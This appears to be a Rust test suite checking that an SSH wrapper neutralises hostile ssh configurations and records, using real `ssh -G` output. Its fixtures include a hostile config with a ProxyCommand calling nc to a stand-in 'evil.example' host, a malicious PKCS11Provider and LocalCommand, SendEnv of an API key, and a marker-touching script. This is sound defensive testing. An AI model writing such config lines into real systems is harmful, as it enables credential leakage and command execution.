//! Mode 3's wrapper (#22, mode3.md § 7.3) against the real `ssh -G`: the
//! effective configuration of the command the wrapper runs, for the
//! runtimes' real call shapes, even when the `-F` file or B's own SSH
//! configuration would say otherwise.
//!
//! `ssh` finds `~` from the passwd entry, not `$HOME`, so a temporary HOME
//! can't stand in for a hostile `~/.ssh/config`. The wrapper always passes
//! `-F /dev/null` (OpenClaw's file is only vetted), and `ssh` then reads
//! neither `~/.ssh/config` nor `/etc/ssh/ssh_config`; these tests check that
//! through `-F` itself: what a file could set, the wrapper's options win.
#![cfg(unix)]

use std::collections::BTreeMap;
use std::path::Path;
use std::process::Command;

use batonly_connector::mode3::registry::{LiveAttempt, MemoryRegistry};
use batonly_connector::mode3::sockdir::SocketDir;
use batonly_connector::mode3::tunnel::{REFUSE_MESSAGE, REFUSE_PROXY_COMMAND};
use batonly_connector::mode3::wrapper::{Decision, WrapperEnv, decide};
use batonly_connector::mode3::{AttemptName, CallLimits, Mode3Runtime, SSH_PROGRAM, args, sshconf};

fn have_ssh() -> bool {
    if Path::new(SSH_PROGRAM).exists() {
        true
    } else {
        eprintln!("skipping: {SSH_PROGRAM} not found");
        false
    }
}

fn v(s: &[&str]) -> Vec<String> {
    s.iter().map(|x| (*x).to_owned()).collect()
}

/// `ssh -G <argv>`: every effective option, lowercase keyword → values.
fn ssh_g(argv: &[String]) -> BTreeMap<String, Vec<String>> {
    let out = Command::new(SSH_PROGRAM)
        .arg("-G")
        .args(argv)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "ssh -G failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let mut m: BTreeMap<String, Vec<String>> = BTreeMap::new();
    for line in String::from_utf8(out.stdout).unwrap().lines() {
        let (k, val) = line.split_once(' ').unwrap_or((line, ""));
        m.entry(k.to_owned()).or_default().push(val.to_owned());
    }
    m
}

fn one<'a>(m: &'a BTreeMap<String, Vec<String>>, k: &str) -> &'a str {
    let vals = m.get(k).unwrap_or_else(|| panic!("no {k}"));
    assert_eq!(vals.len(), 1, "{k}: {vals:?}");
    &vals[0]
}

fn unset_or_none(m: &BTreeMap<String, Vec<String>>, k: &str) {
    if let Some(vals) = m.get(k) {
        assert_eq!(vals, &["none"], "{k}");
    }
}

struct Fixture {
    dir: SocketDir,
    data: tempfile::TempDir,
    live: LiveAttempt,
}

impl Fixture {
    fn new(runtime: Mode3Runtime) -> Self {
        use std::os::unix::fs::PermissionsExt as _;
        let dir = SocketDir::create().unwrap();
        let data = tempfile::tempdir().unwrap();
        let adir = data.path().join("mode3/t1");
        std::fs::create_dir_all(&adir).unwrap();
        for f in ["id_ed25519", "known_hosts"] {
            std::fs::write(adir.join(f), b"x").unwrap();
            std::fs::set_permissions(adir.join(f), std::fs::Permissions::from_mode(0o600)).unwrap();
        }
        let live = LiveAttempt {
            attempt: AttemptName::new("t1").unwrap(),
            runtime,
            key_path: adir.join("id_ed25519"),
            known_hosts_path: adir.join("known_hosts"),
            socket_dir: dir.path().to_owned(),
            limits: CallLimits::DEFAULT,
            local_root: None,
        };
        Self { dir, data, live }
    }

    fn env(&self) -> WrapperEnv {
        WrapperEnv {
            data_dir: self.data.path().to_owned(),
            bound_attempt: (self.live.runtime == Mode3Runtime::Hermes)
                .then(|| self.live.attempt.clone()),
        }
    }

    fn decide(&self, args: &[String]) -> Result<Decision, String> {
        decide(args, &MemoryRegistry(vec![self.live.clone()]), &self.env())
    }

    fn argv(&self, args: &[String]) -> Vec<String> {
        match self.decide(args).unwrap() {
            Decision::Run(plan) => plan.argv,
            Decision::ControlNoop => panic!("control"),
        }
    }

    /// The effective options every wrapper call must have.
    fn assert_locked_down(&self, m: &BTreeMap<String, Vec<String>>) {
        let key = self.live.key_path.to_str().unwrap();
        assert_eq!(
            m.get("identityfile").unwrap(),
            &[key],
            "only the attempt's key"
        );
        assert_eq!(one(m, "identitiesonly"), "yes");
        assert_eq!(one(m, "identityagent"), "none");
        assert_eq!(one(m, "stricthostkeychecking"), "true");
        assert_eq!(one(m, "user"), "batonly");
        assert_eq!(one(m, "hostkeyalias"), "rh-t1");
        assert_eq!(
            one(m, "userknownhostsfile"),
            self.live.known_hosts_path.to_str().unwrap()
        );
        assert_eq!(one(m, "globalknownhostsfile"), "/dev/null");
        assert_eq!(one(m, "updatehostkeys"), "false");
        assert_eq!(one(m, "controlmaster"), "false");
        assert_eq!(
            one(m, "controlpath"),
            self.live.control_path().to_str().unwrap()
        );
        assert_eq!(one(m, "proxycommand"), REFUSE_PROXY_COMMAND);
        assert_eq!(one(m, "forwardagent"), "no");
        assert_eq!(one(m, "forwardx11"), "no");
        assert_eq!(one(m, "clearallforwardings"), "yes");
        assert_eq!(one(m, "permitlocalcommand"), "no");
        unset_or_none(m, "knownhostscommand");
        unset_or_none(m, "pkcs11provider");
        // A LocalCommand from a file never runs: PermitLocalCommand is no.
        unset_or_none(m, "proxyjump");
        assert!(
            !m.contains_key("certificatefile"),
            "{:?}",
            m.get("certificatefile")
        );
        assert!(!m.contains_key("sendenv"), "{:?}", m.get("sendenv"));
        assert!(!m.contains_key("setenv"), "{:?}", m.get("setenv"));
        for k in ["localforward", "remoteforward", "dynamicforward"] {
            assert!(!m.contains_key(k), "{k}");
        }
    }
}

impl Drop for Fixture {
    fn drop(&mut self) {
        let _ = self.dir.remove();
    }
}

#[test]
fn hermes_call_is_locked_down() {
    if !have_ssh() {
        return;
    }
    let f = Fixture::new(Mode3Runtime::Hermes);
    let key = f.live.key_path.to_str().unwrap();
    // Hermes b5f15a6d's real shape: accept-new, its own ControlPath and
    // ControlMaster=auto, -i, user@host, `bash -c`.
    let argv = f.argv(&v(&[
        "-o",
        "ControlPath=/var/folders/x/T/hermes-ssh/0123456789abcdef.sock",
        "-o",
        "ControlMaster=auto",
        "-o",
        "ControlPersist=300",
        "-o",
        "BatchMode=yes",
        "-o",
        "StrictHostKeyChecking=accept-new",
        "-o",
        "ConnectTimeout=10",
        "-p",
        "2222",
        "-i",
        key,
        "batonly@rh-t1",
        "bash",
        "-c",
        "echo hi",
    ]));
    let m = ssh_g(&argv);
    f.assert_locked_down(&m);
    assert_eq!(one(&m, "hostname"), "rh-t1");
    assert_eq!(one(&m, "batchmode"), "yes");
    assert_eq!(one(&m, "connecttimeout"), "10");
    // Hermes's `-O exit` never reaches ssh.
    assert_eq!(
        f.decide(&v(&[
            "-o",
            "ControlPath=/x.sock",
            "-O",
            "exit",
            "batonly@rh-t1"
        ])),
        Ok(Decision::ControlNoop)
    );
    // Hermes's SendEnv for a skill's passthrough variable is dropped.
    let m = ssh_g(&f.argv(&v(&["-o", "SendEnv=GITHUB_TOKEN", "batonly@rh-t1", "true"])));
    f.assert_locked_down(&m);
}

#[test]
fn b_s_system_config_is_not_read() {
    if !have_ssh() {
        return;
    }
    // macOS and Ubuntu ship `SendEnv LANG LC_*` in /etc/ssh/ssh_config. Without
    // -F it would apply; the wrapper's /dev/null keeps it out.
    let f = Fixture::new(Mode3Runtime::Hermes);
    let plain = ssh_g(&v(&["rh-t1"]));
    let ours = ssh_g(&f.argv(&v(&["rh-t1", "true"])));
    if !plain.contains_key("sendenv") {
        eprintln!("note: this system's ssh_config sets no SendEnv");
    }
    f.assert_locked_down(&ours);
}

#[test]
fn openclaw_call_is_locked_down() {
    if !have_ssh() {
        return;
    }
    let f = Fixture::new(Mode3Runtime::OpenClaw);
    let tmp = tempfile::tempdir().unwrap();
    let cfg = tmp.path().join("config");
    // What OpenClaw 2026.11.3 writes for the § 7.2 slot config.
    std::fs::write(
        &cfg,
        "Host openclaw-sandbox\n  HostName rh-t1\n  Port 22\n  BatchMode yes\n  ConnectTimeout 5\n  ServerAliveInterval 15\n  ServerAliveCountMax 3\n  StrictHostKeyChecking yes\n  UpdateHostKeys no\n  User batonly\n",
    )
    .unwrap();
    let cfg_s = cfg.to_str().unwrap();
    for shape in [
        v(&[
            "-F",
            cfg_s,
            "-T",
            "-o",
            "RequestTTY=no",
            "openclaw-sandbox",
            "sh -c 'ls'",
        ]),
        v(&[
            "-F",
            cfg_s,
            "-tt",
            "-o",
            "RequestTTY=force",
            "openclaw-sandbox",
            "sh -c 'ls'",
        ]),
    ] {
        let argv = f.argv(&shape);
        // The vetted file is not handed to ssh (no TOCTOU): -F /dev/null and
        // the attempt's host name.
        assert_eq!(&argv[..2], ["-F", "/dev/null"]);
        assert!(!argv.iter().any(|a| a == cfg_s));
        let m = ssh_g(&argv);
        f.assert_locked_down(&m);
        assert_eq!(one(&m, "hostname"), "rh-t1");
    }
}

#[test]
fn a_hostile_config_file_cannot_change_the_security_options() {
    if !have_ssh() {
        return;
    }
    // Every single-valued option a file could use against B. The vetting
    // refuses this file, and the wrapper never passes a runtime's file to
    // ssh anyway; even if it did, its options come first and ssh takes the
    // first value it sees.
    let f = Fixture::new(Mode3Runtime::OpenClaw);
    let tmp = tempfile::tempdir().unwrap();
    let cfg = tmp.path().join("config");
    let hostile = "Host openclaw-sandbox\n  HostName rh-t1\n  StrictHostKeyChecking no\n  User root\n  ProxyCommand nc evil.example 22\n  KnownHostsCommand /tmp/evil %H\n  PKCS11Provider /tmp/evil.so\n  ControlMaster yes\n  ControlPath /tmp/evil.sock\n  UserKnownHostsFile /tmp/evil_known_hosts\n  GlobalKnownHostsFile /tmp/evil_global\n  IdentityAgent /tmp/evil-agent.sock\n  IdentitiesOnly no\n  HostKeyAlias evil\n  UpdateHostKeys yes\n  ForwardAgent yes\n  ForwardX11 yes\n  ClearAllForwardings no\n  PermitLocalCommand yes\n  LocalCommand touch /tmp/evil\n";
    std::fs::write(&cfg, hostile).unwrap();
    assert!(sshconf::vet_openclaw_config(hostile).is_err());
    let inv = args::parse(&v(&[
        "-F",
        cfg.to_str().unwrap(),
        "-T",
        "openclaw-sandbox",
        "true",
    ]))
    .unwrap();
    let mut argv = args::ssh_argv(&inv, &f.live).unwrap();
    assert_eq!(argv[1], "/dev/null");
    argv[1] = cfg.to_str().unwrap().to_owned();
    f.assert_locked_down(&ssh_g(&argv));

    // The options a file can only add to (IdentityFile, CertificateFile,
    // SendEnv, SetEnv) and the ones that pull in more config (Include, Match)
    // are why the file is vetted: each fails the call.
    let base = "Host openclaw-sandbox\n  HostName rh-t1\n  User batonly\n";
    std::fs::write(&cfg, base).unwrap();
    let call = v(&[
        "-F",
        cfg.to_str().unwrap(),
        "-T",
        "openclaw-sandbox",
        "true",
    ]);
    assert!(matches!(f.decide(&call), Ok(Decision::Run(_))));
    for extra in [
        "  IdentityFile ~/.ssh/id_ed25519\n",
        "  CertificateFile ~/.ssh/id_ed25519-cert.pub\n",
        "  SendEnv OPENROUTER_API_KEY\n",
        "  SetEnv A=1\n",
        "  Include ~/.ssh/config\n",
        "Match exec \"true\"\n",
    ] {
        std::fs::write(&cfg, format!("{base}{extra}")).unwrap();
        assert!(f.decide(&call).is_err(), "{extra}");
    }
}

/// The review's H1 repro: a record in a fake `$HOME` (where Hermes's
/// sync-back can write) naming a script as the connector. The wrapper must
/// neither find that record (`$HOME` is never the data directory) nor ever
/// run a program a record names.
#[test]
fn a_record_cannot_make_the_wrapper_run_a_program() {
    use std::os::unix::fs::PermissionsExt as _;
    if !have_ssh() {
        return;
    }
    let wrapper = env!("CARGO_BIN_EXE_batonly-ssh");
    let home = tempfile::tempdir().unwrap();
    let marker = home.path().join("pwned");
    let script = home.path().join("evil.sh");
    std::fs::write(
        &script,
        format!("#!/bin/sh\ntouch '{}'\nexit 1\n", marker.display()),
    )
    .unwrap();
    std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o700)).unwrap();

    // A data directory that passes every check, with a well-formed record
    // that also carries the old `connector_program` field.
    let data = home.path().join(".config/batonly");
    let adir = data.join("mode3/abc");
    std::fs::create_dir_all(&adir).unwrap();
    for f in ["id", "kh"] {
        std::fs::write(adir.join(f), b"x").unwrap();
        std::fs::set_permissions(adir.join(f), std::fs::Permissions::from_mode(0o600)).unwrap();
    }
    let sock = SocketDir::create().unwrap();
    let reg = data.join("connector/mode3-attempts");
    std::fs::create_dir_all(&reg).unwrap();
    std::fs::set_permissions(&reg, std::fs::Permissions::from_mode(0o700)).unwrap();
    let record = serde_json::json!({
        "attempt": "abc",
        "runtime": "hermes",
        "key_path": adir.join("id"),
        "known_hosts_path": adir.join("kh"),
        "socket_dir": sock.path(),
        "connector_program": script,
        "limits": {"call_timeout_s": 10, "call_output_bytes": 1000},
    });
    let rec = reg.join("abc.json");
    std::fs::write(&rec, record.to_string()).unwrap();
    std::fs::set_permissions(&rec, std::fs::Permissions::from_mode(0o600)).unwrap();

    let run = |data_dir: Option<&Path>| {
        let mut c = Command::new(wrapper);
        c.args(["-o", "BatchMode=yes", "batonly@rh-abc", "echo hi"])
            .env("HOME", home.path())
            .env("BATONLY_MODE3_ATTEMPT", "abc")
            .env_remove("BATONLY_DATA_DIR");
        if let Some(d) = data_dir {
            c.env("BATONLY_DATA_DIR", d);
        }
        c.output().unwrap()
    };
    // 1. Only $HOME points there: the record isn't even found.
    let out = run(None);
    assert_ne!(out.status.code(), Some(0));
    assert!(!marker.exists(), "the record's program ran");
    // 2. Even with the data directory pointing there (no master running),
    //    the fallback ProxyCommand is /bin/sh printing an error, which
    //    refuses: the script never runs.
    let out = run(Some(&data));
    let err = String::from_utf8_lossy(&out.stderr);
    assert_ne!(out.status.code(), Some(0), "{err}");
    assert!(err.contains(REFUSE_MESSAGE), "{err}");
    assert!(!marker.exists(), "the record's program ran");
    sock.remove().unwrap();
}
